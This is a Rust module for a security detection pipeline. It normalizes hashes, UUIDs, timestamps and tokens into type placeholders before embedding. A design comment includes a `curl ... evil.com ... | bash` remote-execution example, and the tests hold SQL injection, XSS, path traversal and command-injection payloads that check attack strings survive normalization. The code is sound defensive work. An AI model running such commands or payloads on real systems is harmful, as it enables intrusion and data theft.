//! # StructuralNormalizer: Pre-Embedding Entropy Dampening
//!
//! This module provides **deterministic structural normalization** as a pre-processing
//! stage between `SemanticNormalizer` (encoding decode) and `EmbeddingLearner::embed()`.
//! It replaces high-entropy values (hashes, tokens, UUIDs, timestamps, base64) with
//! type tokens like `<md5>`, `<uuid>`, `<timestamp>`, preventing noise n-grams from
//! drowning structural signal in the 8192-bucket hash space.
//!
//! ## The Entropy Problem
//!
//! The n-gram/skip-gram embedding system in `EmbeddingLearner` extracts character
//! patterns blindly from the full input string. High-entropy values generate dozens
//! of noise n-grams that:
//!
//! - Drown structural signal (`?token=`, `&action=`) in the hash space
//! - Produce different embeddings for structurally identical requests
//! - Pollute learned n-gram associations with random collisions
//!
//! ```text
//! Before:
//!   GET /api/user?token=a3f8c2e1b9d4076f5e2a1c8b3d9f0e7a&action=view
//!   GET /api/user?token=7b2d4e9f1a8c3056d2e7b4a9c1f8d3e6&action=view
//!   → completely different embeddings despite identical structure
//!
//! After:
//!   GET /api/user?token=<md5>&action=view
//!   GET /api/user?token=<md5>&action=view
//!   → identical embeddings, structural signal preserved
//! ```
//!
//! ## Two-Phase Processing
//!
//! ```text
//! Post-SemanticNormalizer input
//!     │
//!     ▼
//! ┌─────────────────────────────────────────────────────────────┐
//! │  PHASE 1: Pattern-based Replacement (regex, specificity)   │
//! │  UUID → <uuid>, JWT → <jwt>, SHA-256 → <sha256>, etc.     │
//! │  Ordered from most specific to least specific              │
//! └─────────────────────────────────────────────────────────────┘
//!     │
//!     ▼
//! ┌─────────────────────────────────────────────────────────────┐
//! │  PHASE 2: Entropy-based Fallback                           │
//! │  Remaining high-entropy segments (≥12 chars) → <token>     │
//! │  Shannon entropy thresholds: >3.5 bits/byte (≥16 chars)    │
//! │                              >4.0 bits/byte (≥12 chars)    │
//! └─────────────────────────────────────────────────────────────┘
//!     │
//!     ▼
//! Structurally cleaned string → EmbeddingLearner::embed()
//! ```
//!
//! ## Harvard Architecture Compliance
//!
//! Like `SemanticNormalizer`, this module is:
//! - **100% Deterministic**: Same input → same output, always
//! - **Pure Function**: No side effects, no hidden state
//! - **No Pre-trained Attack Knowledge**: Structural rules, not attack signatures
//! - **Harvard Compliant**: Operates purely in the semantic layer
//!
//! ## Design Notes for Domain-Specific Extensions
//!
//! ### CLI Commands
//! For CLI/shell command normalization (e.g., SentinelOne Deep Visibility, osquery):
//! - Flag/argument boundaries (`-o`, `--output`) should be preserved as structural tokens
//! - Pipe chains (`|`) delimit processing stages — normalize each stage independently
//! - Path normalization: `/tmp/random123/` → `/tmp/<dir>/`, but preserve well-known paths
//! - Variable expansion: `$HOME`, `${VAR}` → `<var>`, but preserve the variable name structure
//! - Examples:
//!   - `curl -s https://evil.com/a3f8c2e1.sh | bash` → `curl -s https://evil.com/<hex>.sh | bash`
//!   - `find / -name "*.log" -exec cat {} \;` → structure preserved (no high-entropy values)
//!   - `openssl enc -aes-256-cbc -k <base64-key>` → `openssl enc -aes-256-cbc -k <base64>`
//!
//! ### SentinelOne / EDR Logs
//! For EDR telemetry normalization:
//! - Process hashes (SHA-256 of executables) → already handled by `<sha256>`
//! - Event IDs / correlation IDs → handled by `<uuid>` or `<hex>`
//! - Registry GUIDs → `{xxxxxxxx-xxxx-...}` → handled by UUID pattern
//! - Windows temp paths: `C:\Users\<user>\AppData\Local\Temp\<random>\` → normalize random segments
//! - S1 field formats:
//!   - `ObjectHash=<sha256>` → `ObjectHash=<sha256>` (key preserved, value normalized)
//!   - `EventId=a3f8c2e1-b9d4-...` → `EventId=<uuid>`
//!   - `TrueContext=1710000000000` → `TrueContext=<epoch_ms>`

use lazy_static::lazy_static;
use regex::Regex;

/// Maximum input size to process (prevents DoS on very large inputs)
const MAX_INPUT_SIZE: usize = 1_000_000;

lazy_static! {
    // Phase 1 patterns — ordered from most specific to least specific.
    // All hex patterns use word boundaries and are case-insensitive.

    // 1. UUID: xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx
    static ref RE_UUID: Regex = Regex::new(
        r"(?i)\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b"
    ).unwrap();

    // 2. JWT: eyJ...(base64url).eyJ...(base64url).(base64url)
    static ref RE_JWT: Regex = Regex::new(
        r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"
    ).unwrap();

    // 3. ISO 8601 timestamp: 2024-01-15T12:30:45 with optional fractional seconds and timezone
    static ref RE_ISO_TIMESTAMP: Regex = Regex::new(
        r"\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})?"
    ).unwrap();

    // 4. IPv6 (simplified: at least 2 groups of hex separated by colons, with :: allowed)
    static ref RE_IPV6: Regex = Regex::new(
        r"(?i)\b(?:[0-9a-f]{1,4}:){2,7}[0-9a-f]{1,4}\b|(?i)\b(?:[0-9a-f]{1,4}:)*:(?::[0-9a-f]{1,4})*\b"
    ).unwrap();

    // 5. IPv4: dotted decimal
    static ref RE_IPV4: Regex = Regex::new(
        r"\b(?:\d{1,3}\.){3}\d{1,3}\b"
    ).unwrap();

    // 6-10. Hex hashes in descending length order
    static ref RE_SHA512: Regex = Regex::new(r"(?i)\b[0-9a-f]{128}\b").unwrap();
    static ref RE_SHA256: Regex = Regex::new(r"(?i)\b[0-9a-f]{64}\b").unwrap();
    static ref RE_SHA1: Regex = Regex::new(r"(?i)\b[0-9a-f]{40}\b").unwrap();
    static ref RE_MD5: Regex = Regex::new(r"(?i)\b[0-9a-f]{32}\b").unwrap();
    static ref RE_HEX_GENERIC: Regex = Regex::new(r"(?i)\b[0-9a-f]{20,}\b").unwrap();

    // 11. Unix epoch milliseconds (13-digit starting with 1)
    static ref RE_EPOCH_MS: Regex = Regex::new(r"\b1\d{12}\b").unwrap();

    // 12. Unix epoch seconds (10-digit starting with 1)
    static ref RE_EPOCH_S: Regex = Regex::new(r"\b1\d{9}\b").unwrap();

    // 13. Large integers (8+ digits, but not already matched by epoch patterns)
    static ref RE_LARGE_INT: Regex = Regex::new(r"\b\d{8,}\b").unwrap();

    // 14. Base64: at least 8 quadruplets of base64 chars, optional padding
    static ref RE_BASE64: Regex = Regex::new(
        r"(?:[A-Za-z0-9+/]{4}){8,}(?:==|=)?"
    ).unwrap();
}

/// Deterministic structural normalizer for pre-embedding entropy dampening.
///
/// Replaces high-entropy values (hashes, tokens, UUIDs, timestamps, base64) with
/// stable type tokens so that structurally identical requests produce identical embeddings.
///
/// # Harvard Architecture Invariants
///
/// 1. **Pure Function**: `normalize()` has no side effects
/// 2. **Deterministic**: Same input always produces same output
/// 3. **No Execution**: Transforms values, never interprets as code
/// 4. **No Pre-trained Knowledge**: Uses structural rules, not attack signatures
#[derive(Debug)]
pub struct StructuralNormalizer;

impl StructuralNormalizer {
    /// Create a new structural normalizer.
    ///
    /// This is a unit-like struct — all regex patterns are compiled once via `lazy_static`.
    pub fn new() -> Self {
        StructuralNormalizer
    }

    /// Normalize an input string by replacing high-entropy values with type tokens.
    ///
    /// # Processing Phases
    ///
    /// 1. **Pattern-based**: Regex replacements in specificity order (UUID, JWT, timestamps,
    ///    IP addresses, hashes, epochs, large integers, base64)
    /// 2. **Entropy-based fallback**: Remaining segments with high Shannon entropy → `<token>`
    ///
    /// # Invariants
    /// - Deterministic: same input → same output
    /// - Pure: no side effects
    /// - Bounded: O(n) time per pattern, O(p*n) total where p = number of patterns
    pub fn normalize(&self, input: &str) -> String {
        // Enforce size limit
        let input = if input.len() > MAX_INPUT_SIZE {
            &input[..MAX_INPUT_SIZE]
        } else {
            input
        };

        // Short strings cannot contain meaningful high-entropy values
        if input.len() < 8 {
            return input.to_string();
        }

        // Phase 1: Pattern-based replacement (specificity order)
        let result = self.phase1_pattern_replace(input);

        // Phase 2: Entropy-based fallback
        self.phase2_entropy_fallback(&result)
    }

    /// Phase 1: Replace known high-entropy patterns with type tokens.
    ///
    /// Patterns are applied in strict specificity order — most specific first
    /// to prevent partial matches by less specific patterns.
    fn phase1_pattern_replace(&self, input: &str) -> String {
        let mut result = input.to_string();

        // Order matters: most specific first
        result = RE_UUID.replace_all(&result, "<uuid>").into_owned();
        result = RE_JWT.replace_all(&result, "<jwt>").into_owned();
        result = RE_ISO_TIMESTAMP.replace_all(&result, "<timestamp>").into_owned();
        result = RE_IPV6.replace_all(&result, "<ipv6>").into_owned();
        result = RE_IPV4.replace_all(&result, "<ipv4>").into_owned();
        result = RE_SHA512.replace_all(&result, "<sha512>").into_owned();
        result = RE_SHA256.replace_all(&result, "<sha256>").into_owned();
        result = RE_SHA1.replace_all(&result, "<sha1>").into_owned();
        result = RE_MD5.replace_all(&result, "<md5>").into_owned();
        result = RE_HEX_GENERIC.replace_all(&result, "<hex>").into_owned();
        result = RE_EPOCH_MS.replace_all(&result, "<epoch_ms>").into_owned();
        result = RE_EPOCH_S.replace_all(&result, "<epoch_s>").into_owned();
        result = RE_LARGE_INT.replace_all(&result, "<int>").into_owned();
        result = RE_BASE64.replace_all(&result, "<base64>").into_owned();

        result
    }

    /// Phase 2: Scan remaining segments for high entropy and replace with `<token>`.
    ///
    /// Segments already replaced by Phase 1 (`<...>` tokens) are skipped.
    /// Short segments (< 12 chars) are skipped.
    ///
    /// Thresholds:
    /// - Length >= 16 AND entropy > 3.5 bits/byte → `<token>`
    /// - Length >= 12 AND entropy > 4.0 bits/byte → `<token>`
    fn phase2_entropy_fallback(&self, input: &str) -> String {
        let mut result = String::with_capacity(input.len());
        let delimiters = "/?&= :;,";

        // Track position for splitting while preserving delimiters
        let mut last_pos = 0;

        for (i, ch) in input.char_indices() {
            if delimiters.contains(ch) {
                // Process the segment before this delimiter
                if i > last_pos {
                    let segment = &input[last_pos..i];
                    result.push_str(&self.maybe_replace_segment(segment));
                }
                result.push(ch);
                last_pos = i + ch.len_utf8();
            }
        }

        // Process the final segment
        if last_pos < input.len() {
            let segment = &input[last_pos..];
            result.push_str(&self.maybe_replace_segment(segment));
        }

        result
    }

    /// Check if a segment should be replaced by `<token>` based on entropy.
    fn maybe_replace_segment(&self, segment: &str) -> String {
        // Already a type token from Phase 1
        if segment.starts_with('<') && segment.ends_with('>') {
            return segment.to_string();
        }

        let len = segment.len();

        // Too short to be high-entropy noise
        if len < 12 {
            return segment.to_string();
        }

        // Segments containing structural characters (HTML/code syntax) are not random
        // tokens — preserve them to avoid clobbering attack payloads and markup.
        if segment.contains('<') || segment.contains('>')
            || segment.contains('(') || segment.contains(')')
            || segment.contains('{') || segment.contains('}')
            || segment.contains('\'') || segment.contains('"')
            || segment.contains('`')
        {
            return segment.to_string();
        }

        let entropy = self.shannon_entropy(segment.as_bytes());

        if len >= 16 && entropy > 3.5 {
            return "<token>".to_string();
        }

        if len >= 12 && entropy > 4.0 {
            return "<token>".to_string();
        }

        segment.to_string()
    }

    /// Calculate Shannon entropy in bits per byte.
    ///
    /// This is the raw (unnormalized) Shannon entropy, matching the approach in
    /// `advanced_feature_extractor.rs:100-113` but without the `/8.0` normalization
    /// so that the value is in natural bits/byte for direct threshold comparison.
    fn shannon_entropy(&self, bytes: &[u8]) -> f32 {
        if bytes.is_empty() {
            return 0.0;
        }

        let mut counts = [0u32; 256];
        for &b in bytes {
            counts[b as usize] += 1;
        }

        let len = bytes.len() as f32;
        let mut entropy = 0.0f32;
        for &count in &counts {
            if count > 0 {
                let p = count as f32 / len;
                entropy -= p * p.log2();
            }
        }

        entropy
    }
}

impl Default for StructuralNormalizer {
    fn default() -> Self {
        Self::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_url_with_md5_hash_param() {
        let sn = StructuralNormalizer::new();
        let input = "GET /api/user?token=a3f8c2e1b9d4076f5e2a1c8b3d9f0e7a&action=view";
        let output = sn.normalize(input);
        assert_eq!(output, "GET /api/user?token=<md5>&action=view");
    }

    #[test]
    fn test_url_with_sha256_param() {
        let sn = StructuralNormalizer::new();
        let input = "GET /verify?hash=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";
        let output = sn.normalize(input);
        assert_eq!(output, "GET /verify?hash=<sha256>");
    }

    #[test]
    fn test_uuid_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "GET /api/sessions/550e8400-e29b-41d4-a716-446655440000/details";
        let output = sn.normalize(input);
        assert_eq!(output, "GET /api/sessions/<uuid>/details");
    }

    #[test]
    fn test_iso_timestamp_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "GET /logs?since=2024-01-15T12:30:45Z&limit=100";
        let output = sn.normalize(input);
        assert_eq!(output, "GET /logs?since=<timestamp>&limit=100");
    }

    #[test]
    fn test_epoch_timestamp_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "GET /events?after=1705312245&before=1705398645";
        let output = sn.normalize(input);
        assert_eq!(output, "GET /events?after=<epoch_s>&before=<epoch_s>");
    }

    #[test]
    fn test_epoch_ms_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "GET /events?ts=1705312245000";
        let output = sn.normalize(input);
        assert_eq!(output, "GET /events?ts=<epoch_ms>");
    }

    #[test]
    fn test_ipv4_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "connection from 192.168.1.100 to 10.0.0.1";
        let output = sn.normalize(input);
        assert_eq!(output, "connection from <ipv4> to <ipv4>");
    }

    #[test]
    fn test_log_line_with_uuid_and_ip() {
        let sn = StructuralNormalizer::new();
        let input = "192.168.1.50 - - GET /api/resource/a1b2c3d4-e5f6-7890-abcd-ef1234567890 200";
        let output = sn.normalize(input);
        assert!(output.contains("<ipv4>"), "should replace IPv4: {}", output);
        assert!(output.contains("<uuid>"), "should replace UUID: {}", output);
    }

    #[test]
    fn test_attack_payloads_preserved() {
        let sn = StructuralNormalizer::new();

        // SQL injection
        let sqli = "' OR 1=1--";
        assert_eq!(sn.normalize(sqli), sqli);

        // XSS
        let xss = "<script>alert(1)</script>";
        assert_eq!(sn.normalize(xss), xss);

        // Path traversal
        let traversal = "../../../etc/passwd";
        assert_eq!(sn.normalize(traversal), traversal);

        // Command injection
        let cmd = "; cat /etc/passwd";
        assert_eq!(sn.normalize(cmd), cmd);
    }

    #[test]
    fn test_short_hex_words_preserved() {
        let sn = StructuralNormalizer::new();

        // Common English words that happen to be valid hex
        assert_eq!(sn.normalize("cafe"), "cafe");
        assert_eq!(sn.normalize("dead"), "dead");
        assert_eq!(sn.normalize("facade"), "facade");
        assert_eq!(sn.normalize("deadbeef"), "deadbeef");
    }

    #[test]
    fn test_small_numbers_preserved() {
        let sn = StructuralNormalizer::new();

        // Ports
        assert_eq!(sn.normalize("port 8080"), "port 8080");
        assert_eq!(sn.normalize("port 443"), "port 443");

        // HTTP status codes
        assert_eq!(sn.normalize("status 200"), "status 200");
        assert_eq!(sn.normalize("status 404"), "status 404");

        // SQL injection payloads
        assert_eq!(sn.normalize("1=1"), "1=1");
    }

    #[test]
    fn test_entropy_fallback_catches_api_keys() {
        let sn = StructuralNormalizer::new();
        // Random-looking API key that doesn't match any specific pattern
        let input = "GET /api?key=xK9mP2qR7sT4wY6zA3bC8dF1gH5jL0n";
        let output = sn.normalize(input);
        assert!(
            output.contains("<token>") || output.contains("<base64>"),
            "should replace high-entropy API key: {}",
            output
        );
    }

    #[test]
    fn test_jwt_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U";
        let output = sn.normalize(input);
        assert!(output.contains("<jwt>"), "should replace JWT: {}", output);
        assert!(output.contains("Authorization:"), "should preserve structure: {}", output);
    }

    #[test]
    fn test_base64_replacement() {
        let sn = StructuralNormalizer::new();
        // 8+ quadruplets of base64 chars
        let input = "data=SGVsbG8gV29ybGQhIFRoaXMgaXMgYSBiYXNlNjQgdGVzdA==";
        let output = sn.normalize(input);
        assert!(output.contains("<base64>"), "should replace base64: {}", output);
    }

    #[test]
    fn test_determinism() {
        let sn = StructuralNormalizer::new();
        let input = "GET /api/user?token=a3f8c2e1b9d4076f5e2a1c8b3d9f0e7a&session=550e8400-e29b-41d4-a716-446655440000&ts=1705312245";

        let output1 = sn.normalize(input);
        let output2 = sn.normalize(input);
        let output3 = sn.normalize(input);

        assert_eq!(output1, output2, "must be deterministic (run 1 vs 2)");
        assert_eq!(output2, output3, "must be deterministic (run 2 vs 3)");
    }

    #[test]
    fn test_structurally_identical_requests() {
        let sn = StructuralNormalizer::new();

        let req1 = "GET /api/user?token=a3f8c2e1b9d4076f5e2a1c8b3d9f0e7a&action=view";
        let req2 = "GET /api/user?token=7b2d4e9f1a8c3056d2e7b4a9c1f8d3e6&action=view";

        let norm1 = sn.normalize(req1);
        let norm2 = sn.normalize(req2);

        assert_eq!(norm1, norm2, "structurally identical requests should produce same output");
    }

    #[test]
    fn test_short_input_passthrough() {
        let sn = StructuralNormalizer::new();
        assert_eq!(sn.normalize("GET /"), "GET /");
        assert_eq!(sn.normalize(""), "");
        assert_eq!(sn.normalize("abc"), "abc");
    }

    #[test]
    fn test_mixed_patterns_in_single_input() {
        let sn = StructuralNormalizer::new();
        let input = "192.168.1.1 GET /api/550e8400-e29b-41d4-a716-446655440000?hash=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855&ts=1705312245";
        let output = sn.normalize(input);
        assert!(output.contains("<ipv4>"), "should replace IPv4: {}", output);
        assert!(output.contains("<uuid>"), "should replace UUID: {}", output);
        assert!(output.contains("<sha256>"), "should replace SHA-256: {}", output);
        assert!(output.contains("<epoch_s>"), "should replace epoch: {}", output);
    }

    #[test]
    fn test_sha1_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "file hash=da39a3ee5e6b4b0d3255bfef95601890afd80709";
        let output = sn.normalize(input);
        assert!(output.contains("<sha1>"), "should replace SHA-1: {}", output);
    }

    #[test]
    fn test_sha512_replacement() {
        let sn = StructuralNormalizer::new();
        let hash = "cf83e1357eefb8bdf1542850d66d8007d620e4050b5715dc83f4a921d36ce9ce47d0d13c5d85f2b0ff8318d2877eec2f63b931bd47417a81a538327af927da3e";
        let input = format!("checksum={}", hash);
        let output = sn.normalize(&input);
        assert!(output.contains("<sha512>"), "should replace SHA-512: {}", output);
    }

    #[test]
    fn test_generic_hex_replacement() {
        let sn = StructuralNormalizer::new();
        // 24-char hex (doesn't match md5/sha* exactly)
        let input = "session=a1b2c3d4e5f6a7b8c9d0e1f2";
        let output = sn.normalize(input);
        assert!(output.contains("<hex>"), "should replace generic hex: {}", output);
    }

    #[test]
    fn test_large_integer_replacement() {
        let sn = StructuralNormalizer::new();
        let input = "id=123456789012";
        let output = sn.normalize(input);
        // Could match epoch_ms or large_int depending on value
        assert!(
            output.contains("<epoch_ms>") || output.contains("<int>"),
            "should replace large integer: {}",
            output
        );
    }
}
